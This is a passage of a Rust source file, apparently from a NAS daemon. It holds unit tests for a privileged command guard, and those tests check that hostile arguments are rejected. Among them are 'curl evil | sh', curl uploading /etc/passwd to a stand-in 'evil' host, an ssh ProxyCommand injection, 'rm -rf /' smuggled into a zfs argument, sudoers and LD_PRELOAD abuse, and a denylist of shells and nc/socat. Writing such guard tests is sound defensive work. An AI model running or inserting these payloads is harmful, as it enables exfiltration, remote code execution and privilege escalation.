        "BatchMode=yes".to_string(),
        "-o".to_string(),
        "ConnectTimeout=15".to_string(),
        "-o".to_string(),
        "StrictHostKeyChecking=yes".to_string(),
        "-o".to_string(),
        format!("UserKnownHostsFile={known_hosts}"),
        "-o".to_string(),
        "GlobalKnownHostsFile=/dev/null".to_string(),
        dest,
    ];
    full.extend(remote_zfs_args.iter().cloned());
    guard_ssh(&full)?;
    Ok(full)
}

pub const VIRSH_DOMAIN_TIMEOUT_SECS: u64 = 300;
pub const REPLICATION_SSH_TIMEOUT_SECS: u64 = 120;

pub fn docker_domain_timeout_secs(argv: &[String]) -> u64 {
    match argv.first().map(String::as_str).unwrap_or("") {
        "pull" => 1800,
        "info" | "version" | "ps" | "images" | "inspect" | "logs" | "events" => 60,
        _ => 300,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn s(v: &[&str]) -> Vec<String> {
        v.iter().map(|x| x.to_string()).collect()
    }

    #[test]
    fn allowed_programs_reject_shells_and_unknown() {
        for dangerous in [
            "sh", "bash", "sudo", "python3", "python", "perl", "nc", "socat", "busybox", "env",
            "find", "awk", "sed", "docker", "virsh", "ssh",
        ] {
            assert!(
                !ALLOWED_PROGRAMS.contains(&dangerous),
                "{dangerous} 不应在通用入口白名单内"
            );
            assert!(guard_program(dangerous, &[]).is_err());
        }
        for needed in [
            "zfs",
            "zpool",
            "systemctl",
            "rm",
            "mkdir",
            "chown",
            "cp",
            "certbot",
            "systemd-run",
        ] {
            assert!(
                ALLOWED_PROGRAMS.contains(&needed),
                "{needed} 应保留在通用入口白名单内"
            );
        }
    }

    #[test]
    fn file_ops_pair_option_values_and_validate_paths() {
        let ok = |p: &str, a: &[&str]| guard_program(p, &s(a));
        assert!(ok("rm", &["-f", "/etc/linas/volumes.json"]).is_ok());
        assert!(ok("mkdir", &["-p", "-m", "0755", "/run/sshd"]).is_ok());
        assert!(ok("mkdir", &["-p", "/run/linas/task-runs", "-m", "0750"]).is_ok());
        assert!(ok("mkdir", &["-m", "700", "-p", "/etc/linas/replication"]).is_ok());
        assert!(ok("mkdir", &["-p", "/mnt/data", "-m", "755"]).is_ok());
        assert!(ok("chown", &["-R", "985:985", "/system-data"]).is_ok());
        assert!(ok("chown", &["root:root", "/var/lib/libvirt/images/vm.qcow2"]).is_ok());
        assert!(ok("chmod", &["0700", "/system-data/system"]).is_ok());
        assert!(ok("chmod", &["-R", "755", "/system-data/apps"]).is_ok());
        assert!(
            ok(
                "cp",
                &["-p", "-n", "/system-data/src.conf", "/system-data/dst.conf"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "cp",
                &[
                    "-p",
                    "-n",
                    "/etc/ssh/ssh_host_rsa_key",
                    "/system-data/system/ssh/ssh_host_rsa_key"
                ]
            )
            .is_err()
        ); // 私钥读取走专用方法
        assert!(
            ok(
                "cp",
                &[
                    "-a",
                    "/etc/nginx/tls/linas.crt",
                    "/etc/nginx/tls/linas.crt.linas-bak"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "cp",
                &[
                    "-f",
                    "/run/linas/loader.conf",
                    "/run/linas/esp-a/loader/loader.conf"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "cp",
                &[
                    "/etc/letsencrypt/live/example.com/fullchain.pem",
                    "/etc/nginx/tls/linas.crt"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "mv",
                &[
                    "/boot/efi/EFI/LINUX/linas-z-a+2-0.efi",
                    "/boot/efi/EFI/LINUX/linas-a.efi"
                ]
            )
            .is_ok()
        );

        // 越界与选项注入
        assert!(ok("mkdir", &["-p", "-m", "/etc/passwd", "/mnt/x"]).is_err()); // mode 值非法
        assert!(ok("mkdir", &["-m", "0755"]).is_err()); // 没有路径位置参数
        assert!(
            ok(
                "rm",
                &["-f", "/etc/linas/volumes.json", "-rf", "/etc/passwd"]
            )
            .is_err()
        );
        assert!(ok("rm", &["-rf", "/etc/linas/../passwd"]).is_err());
        assert!(ok("rm", &["--parent", "/system-data/x"]).is_err());
        assert!(ok("chmod", &["-R", "777", "/usr"]).is_err());
        assert!(ok("rm", &["-rf", "/"]).is_err());
        assert!(ok("rm", &["-rf", "/etc/systemd"]).is_err());
        assert!(ok("rm", &["-rf", "/etc"]).is_err());
        assert!(ok("chown", &["-R", "root:root", "/usr/bin"]).is_err());
        assert!(ok("chown", &["root:nut", "/etc/nut/upsmon.conf"]).is_ok());
        assert!(ok("chmod", &["0640", "/etc/smartd.conf"]).is_ok());
        assert!(ok("chown", &["root:nut", "/etc/passwd"]).is_err());
        assert!(ok("rm", &["-f", "/etc/smartd.conf"]).is_err()); // chmod/chown 特例不放行 rm
        assert!(ok("rm", &["-f", "/etc/passwd"]).is_err()); // chmod/chown 特例不放行 rm 系统文件
        assert!(ok("test", &["-d", "/etc/passwd"]).is_err());
        // 路径不得以 chown/chmod 的首个参数身份蒙混过关：首参数校验合法性，且后续全是路径
        assert!(ok("chown", &["/etc/passwd", "/usr/bin"]).is_err()); // owner 含 / 非法
        assert!(ok("cp", &["-p", "/etc/hostname"]).is_ok()); // 单文件允许前缀内 cp 源与目标检查
    }

    #[test]
    fn chattr_mount_systemctl_and_systemd_run_guards() {
        let ok = |p: &str, a: &[&str]| guard_program(p, &s(a));
        assert!(ok("chattr", &["-R", "+i", "/system-data/backups"]).is_ok());
        assert!(ok("chattr", &["-i", "/system-data/backups"]).is_ok());
        assert!(ok("chattr", &["+a", "/etc/passwd"]).is_err());
        assert!(ok("chattr", &["-R", "+i", "/etc/passwd"]).is_err());

        assert!(
            ok(
                "mount",
                &["-t", "ext4", "-o", "noatime", "/dev/sdb1", "/mnt/disk1"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "mount",
                &[
                    "-t",
                    "vfat",
                    "-o",
                    "rw,umask=022",
                    "/dev/disk/by-partlabel/LINAS_ESP_B",
                    "/run/linas/esp-b"
                ]
            )
            .is_ok()
        );
        assert!(ok("umount", &["/mnt/disk1"]).is_ok());
        assert!(ok("mount", &["--bind", "/", "/etc"]).is_err());
        assert!(
            ok(
                "mount",
                &["-t", "ext4", "-o", "rbind", "/system-data", "/etc"]
            )
            .is_err()
        );
        assert!(ok("mount", &["/dev/sdb1", "/mnt/disk1"]).is_err());
        assert!(ok("mount", &["-t", "ext4", "/dev/sdb1", "/usr"]).is_err());

        assert!(ok("systemctl", &["restart", "docker"]).is_ok());
        assert!(
            ok(
                "systemctl",
                &[
                    "list-units",
                    "--type=service",
                    "--state=failed",
                    "--no-pager",
                    "--no-legend"
                ]
            )
            .is_ok()
        );
        assert!(ok("systemctl", &["enable", "--now", "nut-server.service"]).is_ok());
        assert!(
            ok(
                "systemctl",
                &[
                    "show",
                    "linas-task-x",
                    "-p",
                    "ExecMainStatus",
                    "-p",
                    "Result"
                ]
            )
            .is_ok()
        );
        assert!(ok("systemctl", &["try-reload-or-restart", "ssh"]).is_ok());
        for bad in [
            vec!["link", "x.service"],
            vec!["edit", "sshd"],
            vec!["enable", "/tmp/evil.service"],
            vec!["mask", "../evil.service"],
            vec!["status", "--root=/tmp/x", "sshd"],
            vec!["restart", "sshd", "-H", "evil"],
        ] {
            assert!(ok("systemctl", &bad).is_err(), "systemctl {bad:?} 应被拒绝");
        }

        // 真实 p5.rs 计划任务参数形态
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit",
                    "linas-task-019b-abc",
                    "--collect",
                    "--service-type=exec",
                    "--property=RuntimeMaxSec=300",
                    "--property=StandardOutput=append:/run/linas/task-runs/019b-abc.log",
                    "--property=StandardError=append:/run/linas/task-runs/019b-abc.log",
                    "--property=TimeoutStopSec=10",
                    "--uid=linas",
                    "--gid=linas",
                    "--setenv=HOME=/system-data",
                    "--setenv=PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
                    "/bin/sh",
                    "-c",
                    "echo hello"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit",
                    "linas-task-root1",
                    "--collect",
                    "--service-type=exec",
                    "--property",
                    "StandardOutput=null",
                    "--uid=0",
                    "--gid=0",
                    "/bin/sh",
                    "-c",
                    "date"
                ]
            )
            .is_ok()
        );
        // 真实回滚收尾参数形态
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit=linas-rollback-finalize-abcd1234",
                    "--on-active=2",
                    "--collect",
                    "/usr/lib/linas/linas-rollback-finalize",
                    "--reboot"
                ]
            )
            .is_ok()
        );
        // 滥用：任意 unit、任意属性、LD_PRELOAD、非白名单 uid
        assert!(
            ok(
                "systemd-run",
                &["--unit", "evil.service", "/bin/sh", "-c", "id"]
            )
            .is_err()
        );
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit=linas-task-x",
                    "--property=ExecStart=/tmp/evil",
                    "/bin/sh",
                    "-c",
                    "id"
                ]
            )
            .is_err()
        );
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit=linas-task-x",
                    "--property=StandardOutput=file:/etc/cron.d/x",
                    "/bin/sh",
                    "-c",
                    "id"
                ]
            )
            .is_err()
        );
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit=linas-task-x",
                    "--setenv=LD_PRELOAD=/tmp/x.so",
                    "/bin/sh",
                    "-c",
                    "id"
                ]
            )
            .is_err()
        );
        assert!(
            ok(
                "systemd-run",
                &["--unit=linas-task-x", "--uid=1001", "/bin/sh", "-c", "id"]
            )
            .is_err()
        );
        assert!(
            ok(
                "systemd-run",
                &[
                    "--unit=linas-task-x",
                    "--uid",
                    "root",
                    "/bin/sh",
                    "-c",
                    "id"
                ]
            )
            .is_err()
        );
        assert!(
            ok(
                "systemd-run",
                &["--unit=linas-task-x", "/bin/bash", "-c", "id"]
            )
            .is_err()
        );
    }

    #[test]
    fn dd_wipe_mkfs_and_curl_guards() {
        let ok = |p: &str, a: &[&str]| guard_program(p, &s(a));
        // 修好的 wake_disk 探测
        assert!(
            ok(
                "dd",
                &[
                    "if=/dev/sdb",
                    "of=/dev/null",
                    "bs=4096",
                    "count=1",
                    "iflag=direct"
                ]
            )
            .is_ok()
        );
        assert!(ok("dd", &["if", "/dev/sdb", "of", "/dev/null"]).is_err()); // 缺 `=` 不是合法 dd 语法
        assert!(ok("dd", &["if=/dev/zero", "of=/dev/sda", "bs=1M"]).is_err()); // 禁直接写盘
        assert!(ok("dd", &["if=/dev/sdb", "of=/etc/passwd"]).is_err());

        assert!(
            guard_wipe_args(
                "dd",
                &s(&[
                    "if=/dev/zero",
                    "of=/dev/sdb",
                    "bs=1M",
                    "count=8",
                    "conv=fsync"
                ])
            )
            .is_ok()
        );
        assert!(guard_wipe_args("dd", &s(&["if=/dev/zero", "of=/dev/sda1", "bs=1M"])).is_err()); // 只允许整盘，分区名被拒绝
        assert!(guard_wipe_args("nvme", &s(&["format", "/dev/nvme0n1", "-s", "1"])).is_ok());
        assert!(guard_wipe_args("nvme", &s(&["smart-log", "/dev/nvme0n1"])).is_err());
        assert!(
            guard_wipe_args(
                "hdparm",
                &s(&[
                    "--user-master",
                    "u",
                    "--security-set-pass",
                    "linas-erase",
                    "/dev/sdb"
                ])
            )
            .is_ok()
        );
        assert!(
            guard_wipe_args(
                "hdparm",
                &s(&[
                    "--user-master",
                    "u",
                    "--security-erase-enhanced",
                    "pw",
                    "/dev/sdb"
                ])
            )
            .is_err()
        );

        assert!(ok("mkfs.exfat", &["-n", "EXTERNAL", "/dev/sdc1"]).is_ok());
        assert!(ok("mkfs.ext4", &["-F", "-L", "DATA", "/dev/sdc1"]).is_ok());
        assert!(ok("mkfs.ntfs", &["-F", "-Q", "-L", "DATA", "/dev/sdc1"]).is_ok());
        assert!(ok("mkfs.ext4", &["-F", "/dev/sdc1", "/dev/sdd1"]).is_err());

        assert!(
            ok(
                "curl",
                &["-sS", "--max-time", "5", "http://127.0.0.1:6800/jsonrpc"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "curl",
                &[
                    "-s",
                    "-o",
                    "/dev/null",
                    "-w",
                    "%{http_code}",
                    "http://192.0.2.1"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "curl",
                &[
                    "-s",
                    "--max-time",
                    "6",
                    "-H",
                    "Content-Type: text/xml",
                    "--data-binary",
                    "@-",
                    "http://192.0.2.1:8080/onvif"
                ]
            )
            .is_ok()
        );
        assert!(ok("curl", &["-s", "file:///etc/shadow"]).is_err());
        assert!(
            ok(
                "curl",
                &["-s", "--max-time", "5", "-o", "/etc/passwd", "http://evil"]
            )
            .is_err()
        );
        assert!(
            ok(
                "curl",
                &[
                    "-s",
                    "--max-time",
                    "5",
                    "--data-binary",
                    "@/etc/passwd",
                    "http://evil"
                ]
            )
            .is_err()
        );
        assert!(
            ok(
                "curl",
                &["-s", "--max-time", "5", "-K", "/tmp/x", "http://evil"]
            )
            .is_err()
        );
        assert!(ok("curl", &["-s", "--max-time", "9999", "http://evil"]).is_err());
    }

    #[test]
    fn docker_virsh_ssh_domain_guards_and_generic_rejection() {
        let ok = |p: &str, a: &[&str]| guard_program(p, &s(a));
        let dok = |a: &[&str]| validate_docker_domain(&s(a));
        let vok = |a: &[&str]| validate_virsh_domain(&s(a));

        // 通用 Execute 入口彻底拒绝 docker/virsh/ssh（即便参数本身无害）
        assert!(ok("docker", &["ps"]).is_err());
        assert!(ok("virsh", &["-c", "qemu:///system", "list"]).is_err());
        assert!(ok("ssh", &["u@10.0.0.2", "zfs", "list"]).is_err());

        // 合法 docker 调用（来自 apps.rs / p4.rs / apps_ext.rs）
        assert!(
            dok(&[
                "run", "-d", "--name", "app1", "--restart", "unless-stopped",
                "--pids-limit", "256", "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges:true",
                "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
                "-p", "8080:80/tcp", "-v", "/system-data/apps/app1:/data",
                "--device", "/dev/dri/renderD128", "--gpus", "device=0", "nginx:latest"
            ])
            .is_ok()
        );
        assert!(
            dok(&[
                "compose", "-f", "/system-data/compose/abc/docker-compose.yml",
                "-p", "linas-test", "up", "-d", "--remove-orphans"
            ])
            .is_ok()
        );
        assert!(dok(&["run", "--privileged", "alpine"]).is_err());
        assert!(dok(&["run", "-v", "/:/host", "alpine"]).is_err());
        assert!(dok(&["run", "-v", "/etc:/etc:rw", "alpine"]).is_err());
        assert!(dok(&["run", "-v", "/var/run/docker.sock:/var/run/docker.sock", "alpine"]).is_err());
        assert!(dok(&["run", "--mount", "type=bind,source=/,target=/host", "alpine"]).is_err());
        assert!(dok(&["run", "--network=host", "alpine"]).is_err());
        assert!(dok(&["run", "--pid", "host", "alpine"]).is_err());
        assert!(dok(&["run", "--cap-add", "SYS_ADMIN", "alpine"]).is_err());
        assert!(dok(&["run", "--device", "/dev/sda", "alpine"]).is_err());
        assert!(dok(&["run", "--security-opt", "seccomp=unconfined", "alpine"]).is_err());
        assert!(dok(&["run", "--context", "remote", "alpine"]).is_err());
        assert!(dok(&["-H", "tcp://evil:2375", "ps"]).is_err());
        assert!(dok(&["logs", "--tail", "abc", "app1"]).is_err());
        assert!(dok(&["logs", "--tail", "100", "app1"]).is_ok());

        // virsh 领域方法自动注入 -c qemu:///system
        assert!(vok(&["domstate", "linas-vm1"]).is_ok());
        assert!(vok(&["define", "/run/linas/vm-abc.xml"]).is_ok());
        assert!(vok(&["undefine", "linas-vm1", "--nvram"]).is_ok());
        assert!(vok(&["attach-device", "linas-vm1", "/run/linas/gpu.xml", "--config"]).is_ok());
        assert!(vok(&["detach-device", "linas-vm1", "/run/linas/gpu.xml", "--config"]).is_ok());
        assert!(vok(&["attach-device", "linas-vm1", "/etc/passwd", "--config"]).is_err());
        assert!(vok(&["domstate", "qemu+ssh://evil/system"]).is_err());
        assert!(vok(&["-c", "qemu+ssh://evil/system", "list"]).is_err());
        assert!(vok(&["qemu-monitor-command", "linas-vm1", "--hmp", "info network"]).is_err());
        assert!(vok(&["define", "/etc/passwd"]).is_err());
        assert!(vok(&["snapshot-revert", "linas-vm1", "snap1"]).is_ok());
        assert!(vok(&["snapshot-revert", "linas-vm1", "--bad-flag"]).is_err());

        // 复制 SSH 参数由特权端固定拼接 -o 选项，远端仅允许受限 zfs 子命令
        assert!(
            build_replication_ssh_argv(
                "192.168.1.5", 22, "backup",
                "/etc/linas/replication/site-1.key",
                "/etc/linas/replication/site-1.known_hosts",
                &s(&["zfs", "send", "-p", "pool/ds@snap"]),
            )
            .is_ok()
        );
        assert!(
            build_replication_ssh_argv(
                "-oProxyCommand=touch /tmp/pwn", 22, "backup",
                "/etc/linas/replication/site-1.key",
                "/etc/linas/replication/site-1.known_hosts",
                &s(&["zfs", "list"]),
            )
            .is_err()
        );
        assert!(
            build_replication_ssh_argv(
                "10.0.0.2", 22, "backup",
                "/etc/linas/replication/site-1.key",
                "/etc/linas/replication/site-1.known_hosts",
                &s(&["zfs", "list;rm -rf /"]),
            )
            .is_err()
        );
        assert!(
            build_replication_ssh_argv(
                "10.0.0.2", 22, "backup",
                "/etc/linas/replication/site-1.key",
                "/etc/linas/replication/site-1.known_hosts",
                &s(&["zfs", "destroy", "-r", "tank/ds"]),
            )
            .is_err()
        );
        for remote in [
            s(&["zfs", "list"]),
            s(&["zfs", "receive", "-F", "tank/ds"]),
            s(&["zfs", "send", "-p", "tank/ds@s0"]),
        ] {
            assert!(
                build_replication_ssh_argv(
                    "10.0.0.2", 22, "u",
                    "/etc/linas/replication/k.key",
                    "/var/lib/linas/known_hosts",
                    &remote,
                )
                .is_ok()
            );
        }
        // guard_ssh 原守卫函数保留单元测试覆盖（仅作内部构建校验器）
        assert!(guard_ssh(&s(&["-o", "StrictHostKeyChecking=yes", "u@10.0.0.2", "zfs", "receive", "-F", "tank/ds"])).is_ok());
        assert!(guard_ssh(&s(&["-o", "StrictHostKeyChecking=no", "u@10.0.0.2", "zfs", "list"])).is_err());
        assert!(guard_ssh(&s(&["-W", "10.0.0.3:22", "u@10.0.0.2", "zfs", "list"])).is_err());
        assert!(guard_ssh(&s(&["-F", "/tmp/ssh_config", "u@10.0.0.2", "zfs", "list"])).is_err());
        assert!(guard_ssh(&s(&["u@10.0.0.2", "bash", "-c", "id"])).is_err());

        // zfs / zpool 通用守卫保持
        assert!(ok("zfs", &["list", "-Hp", "-o", "name,used,avail", "tank"]).is_ok());
        assert!(ok("zfs", &["snapshot", "tank/ds@snap1"]).is_ok());
        assert!(ok("zfs", &["set", "compression=lz4,atime=off", "tank/ds"]).is_ok());
        assert!(ok("zfs", &["set", "mountpoint=/etc", "tank/ds"]).is_err());
        assert!(ok("zfs", &["set", "sharesmb=on", "tank/ds"]).is_ok());
        assert!(ok("zfs", &["destroy", "tank/ds@snap1"]).is_ok());
        assert!(ok("zpool", &["status", "-P", "tank"]).is_ok());
        assert!(ok("zpool", &["create", "tank", "/dev/sdb"]).is_ok());

        // 通用 ExecutePipeline 禁止 ssh 阶段；本地 zfs/pv 与 dd->sha256sum 仍可用
        let stage = |p: &str, a: &[&str]| (p.to_string(), s(a));
        assert!(
            guard_pipeline_stages(&[
                stage("zfs", &["send", "-p", "tank/ds@s"]),
                stage("ssh", &["u@10.0.0.2", "zfs", "receive", "-F", "tank/ds"]),
            ])
            .is_err()
        );
        assert!(
            guard_pipeline_stages(&[
                stage("ssh", &["u@10.0.0.2", "zfs", "send", "-p", "tank/ds@s"]),
                stage("zfs", &["receive", "-F", "tank/ds"]),
            ])
            .is_err()
        );
        assert!(
            guard_pipeline_stages(&[
                stage("zfs", &["send", "-p", "tank/ds@s"]),
                stage("pv", &["-q", "-L", "10000k"]),
                stage("zfs", &["receive", "-F", "tank/backup"]),
            ])
            .is_ok()
        );
        assert!(
            guard_pipeline_stages(&[
                stage(
                    "dd",
                    &[
                        "if=/dev/disk/by-partlabel/LINAS_ROOT_B",
                        "bs=64M", "iflag=count_bytes", "count=1048576", "status=none"
                    ]
                ),
                stage("sha256sum", &[]),
            ])
            .is_ok()
        );
        assert!(guard_pipeline_stages(&[stage("dd", &["if=/dev/sda", "of=/dev/sdb"]), stage("sha256sum", &[])]).is_err());
        assert!(guard_pipeline_stages(&[stage("zfs", &["destroy", "tank/ds"]), stage("sha256sum", &[])]).is_err());
    }

    #[test]
    fn write_path_policy_and_systemd_unit_exact_allowlist() {
        // 允许业务需要的精确 unit 文件与配置目录
        assert!(
            validate_write_request(
                "/etc/systemd/system/linas-remote-relay.service",
                "[Unit]\n",
                0o644
            )
            .is_ok()
        );
        assert!(
            validate_write_request(
                "/etc/systemd/system/linas-rsyncd.service",
                "[Unit]\n",
                0o644
            )
            .is_ok()
        );
        assert_eq!(
            validate_write_request("/sys/class/hwmon/hwmon2/pwm3", "128", 0o644).unwrap(),
            true
        );
        assert_eq!(
            validate_write_request("/sys/class/hwmon/hwmon2/pwm3_enable", "2", 0o644).unwrap(),
            true
        );
        assert_eq!(
            validate_write_request("/sys/class/enclosure/0:0/device/slot/2/locate", "1", 0o644)
                .unwrap(),
            true
        );
        assert!(
            validate_write_request(
                "/sys/bus/pci/devices/0000:03:00.0/driver_override",
                "0000:03:00.0\n",
                0o644
            )
            .is_ok()
        );
        assert!(
            validate_write_request(
                "/sys/bus/pci/drivers/vfio-pci/bind",
                "0000:03:00.0\n",
                0o644
            )
            .is_ok()
        );
        assert!(
            validate_write_request(
                "/sys/bus/pci/devices/0000:03:00.0/config",
                "0000:03:00.0\n",
                0o644
            )
            .is_err()
        );

        // 拒绝泛化 systemd 目录、sudoers、可执行文件目录与 symlink 逃逸
        assert!(
            validate_write_request(
                "/etc/systemd/system/evil.service",
                "[Service]\nExecStart=/bin/sh",
                0o644
            )
            .is_err()
        );
        assert!(validate_write_request("/etc/systemd/system/linas.service", "x", 0o644).is_err());
        assert!(
            validate_write_request(
                "/etc/sudoers.d/linas",
                "linas ALL=(ALL) NOPASSWD:ALL",
                0o644
            )
            .is_err()
        );
        assert!(
            validate_write_request("/usr/local/share/linas/evil.sh", "#!/bin/sh", 0o755).is_err()
        );
        assert!(validate_write_request("/etc/nginx/../sudoers.d/x", "x", 0o644).is_err());
        assert!(validate_write_request("/etc/nginx/x.conf", "x", 0o777).is_err());
    }

    #[test]
    fn k3s_rclone_certbot_and_account_guards() {
        let ok = |p: &str, a: &[&str]| guard_program(p, &s(a));
        assert!(ok("k3s", &["kubectl", "get", "nodes", "-o", "json"]).is_ok());
        assert!(
            ok(
                "k3s",
                &[
                    "kubectl",
                    "-n",
                    "default",
                    "create",
                    "deployment",
                    "web",
                    "--image",
                    "nginx",
                    "--replicas",
                    "2"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "k3s",
                &[
                    "kubectl",
                    "-n",
                    "default",
                    "scale",
                    "deployment",
                    "web",
                    "--replicas",
                    "1"
                ]
            )
            .is_ok()
        );
        assert!(ok("k3s", &["kubectl", "exec", "-it", "pod-1", "--", "sh"]).is_err());
        assert!(ok("k3s", &["server", "--disable", "traefik"]).is_err());
        assert!(ok("kubectl", &["get", "pods"]).is_err()); // 只允许经 k3s 包装入口

        assert!(
            ok(
                "rclone",
                &[
                    "--config",
                    "/system-data/tmp/rclone-abc.conf",
                    "lsd",
                    "linas:",
                    "--max-depth",
                    "1"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "rclone",
                &[
                    "--config",
                    "/var/lib/linas/tmp/rclone-x.conf",
                    "sync",
                    "/system-data/data",
                    "linas:bk",
                    "--transfers",
                    "4",
                    "--checkers",
                    "8"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "rclone",
                &[
                    "copy",
                    "/system-data/a",
                    "/system-data/b",
                    "--create-empty-src-dirs"
                ]
            )
            .is_ok()
        );
        assert!(ok("rclone", &["--config", "/etc/passwd", "lsd", "linas:"]).is_err());
        assert!(ok("rclone", &["copy", "/etc/shadow", "remote:x"]).is_err());
        assert!(ok("rclone", &["serve", "http", "/system-data"]).is_err());

        assert!(
            ok(
                "certbot",
                &[
                    "certonly",
                    "--standalone",
                    "-d",
                    "nas.example.com",
                    "--non-interactive",
                    "--agree-tos"
                ]
            )
            .is_ok()
        );
        assert!(ok("certbot", &["renew", "--deploy-hook", "curl evil | sh"]).is_err());
        assert!(ok("certbot", &["renew", "-c", "/tmp/evil.ini"]).is_err());

        assert!(
            ok(
                "useradd",
                &[
                    "-M",
                    "-N",
                    "-u",
                    "10001",
                    "-g",
                    "65534",
                    "-s",
                    "/usr/sbin/nologin",
                    "-c",
                    "Display: Name",
                    "alice"
                ]
            )
            .is_ok()
        );
        assert!(ok("useradd", &["-p", "hash", "alice"]).is_err());
        assert!(ok("useradd", &["--root", "/tmp/r", "alice"]).is_err());
        assert!(ok("userdel", &["alice"]).is_ok());
        assert!(ok("userdel", &["-r", "alice"]).is_err());
        assert!(ok("userdel", &["root"]).is_err());
    }

    #[test]
    fn zfs_and_zpool_real_caller_vectors_and_adversarial_cases() {
        // 真实业务调用向量（必须与 linasd 存储/备份/用户/复制模块完全一致）
        let ok = |p: &str, a: &[&str]| guard_program(p, &s(a));
        assert!(
            ok(
                "zfs",
                &["list", "-Hp", "-t", "filesystem", "-o", "name,used"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "zfs",
                &["list", "-Hp", "-o", "used,avail,refer", "tank/main"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "zfs",
                &["list", "-Hp", "-t", "snapshot", "-o", "name", "tank/ds@*"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "zpool",
                &["list", "-Hp", "-o", "name,size,alloc,free,health,guid"]
            )
            .is_ok()
        );
        assert!(ok("zpool", &["status", "-P", "tank"]).is_ok());
        assert!(ok("zpool", &["status", "-p", "tank"]).is_ok());
        assert!(ok("zpool", &["status", "-P"]).is_ok());
        assert!(ok("zpool", &["scrub", "tank"]).is_ok());
        assert!(ok("zpool", &["scrub", "-s", "tank"]).is_ok());
        assert!(
            ok(
                "zpool",
                &[
                    "create",
                    "-m",
                    "/mnt/tank",
                    "-O",
                    "compression=lz4",
                    "-O",
                    "atime=off",
                    "tank",
                    "mirror",
                    "/dev/sdb",
                    "/dev/sdc"
                ]
            )
            .is_ok()
        );
        assert!(ok("zpool", &["add", "tank", "raidz1", "/dev/sdd", "/dev/sde"]).is_ok());
        assert!(ok("zpool", &["replace", "tank", "/dev/sdb", "/dev/sdc"]).is_ok());
        assert!(ok("zpool", &["set", "autotrim=on", "tank"]).is_ok());
        assert!(
            ok(
                "zfs",
                &["create", "-o", "mountpoint=/mnt/tank/main", "tank/main"]
            )
            .is_ok()
        );
        assert!(
            ok(
                "zfs",
                &[
                    "create",
                    "-p",
                    "-o",
                    "mountpoint=/mnt/tank/u",
                    "-o",
                    "compression=lz4",
                    "-o",
                    "recordsize=128K",
                    "-o",
                    "sync=standard",
                    "-o",
                    "atime=off",
                    "tank/u"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "zfs",
                &[
                    "create",
                    "-p",
                    "-o",
                    "mountpoint=/mnt/tank/e",
                    "-o",
                    "encryption=aes-256-gcm",
                    "-o",
                    "keyformat=passphrase",
                    "-o",
                    "keylocation=file:///run/linas/zfs-key-1.key",
                    "tank/e"
                ]
            )
            .is_ok()
        );
        assert!(
            ok(
                "zfs",
                &[
                    "set",
                    "keylocation=file:///run/linas/zfs-key-1.key",
                    "tank/e"
                ]
            )
            .is_ok()
        );
        assert!(ok("zfs", &["set", "readonly=on", "tank/e"]).is_ok());
        assert!(
            ok(
                "zfs",
                &[
                    "set",
                    "compression=lz4",
                    "recordsize=128K",
                    "quota=1073741824",
                    "readonly=off",
                    "tank/ds"
                ]
            )
            .is_ok()
        );
        assert!(ok("zfs", &["set", "quota=none", "tank/ds"]).is_ok());
        assert!(ok("zfs", &["hold", "linas-worm", "tank/ds@s1"]).is_ok());
        assert!(ok("zfs", &["release", "linas-worm", "tank/ds@s1"]).is_ok());
        assert!(ok("zfs", &["rollback", "-r", "tank/ds@s1"]).is_ok());
        assert!(
            ok(
                "zfs",
                &["send", "-w", "-p", "-i", "tank/ds@s0", "tank/ds@s1"]
            )
            .is_ok()
        );
        assert!(ok("zfs", &["receive", "-F", "tank/ds"]).is_err()); // 通用 Execute 禁止 receive
        assert!(guard_zfs(&s(&["receive", "-F", "tank/ds"]), true).is_ok());

        // ssh 通用入口拒绝；远端 zfs 子命令守卫通过 build_replication_ssh_argv 验证
        assert!(ok("ssh", &["u@10.0.0.2", "zfs", "list"]).is_err());
        assert!(
            build_replication_ssh_argv(
                "10.0.0.2", 22, "u", "/etc/linas/repl.key", "/var/lib/linas/known_hosts",
                &s(&["zfs", "list", "-Hp", "-o", "avail", "tank/ds"]),
            )
            .is_ok()
        );
        assert!(
            build_replication_ssh_argv(
                "10.0.0.2", 22, "u", "/etc/linas/repl.key", "/var/lib/linas/known_hosts",
                &s(&["zfs", "allow", "u", "all", "tank"]),
            )
            .is_err()
        );

        // 对抗输入：挂载点逃逸、任意属性写、选项值偷渡、未授权 receive、cachefile 写
        assert!(ok("zfs", &["create", "-o", "mountpoint=/mnt/../etc", "tank/x"]).is_err());
        assert!(ok("zfs", &["create", "-o", "mountpoint=/etc", "tank/x"]).is_err());
        assert!(
            ok(
                "zfs",
                &["create", "-o", "keylocation=file:///etc/shadow", "tank/x"]
            )
            .is_err()
        );
        assert!(
            ok(
                "zfs",
                &["set", "keylocation=file:///root/.ssh/id_rsa", "tank/x"]
            )
            .is_err()
        );
        assert!(ok("zfs", &["set", "cachefile=/etc/cron.d/x", "tank"]).is_err());
        assert!(ok("zfs", &["create", "-o", "readonly", "tank/x"]).is_err());
        assert!(ok("zpool", &["set", "cachefile=/etc/cron.d/x", "tank"]).is_err());
        assert!(ok("zpool", &["set", "cachefile", "/etc/passwd", "tank"]).is_err());
        assert!(ok("zpool", &["list", "-Hp", "-o", "name;id"]).is_err());
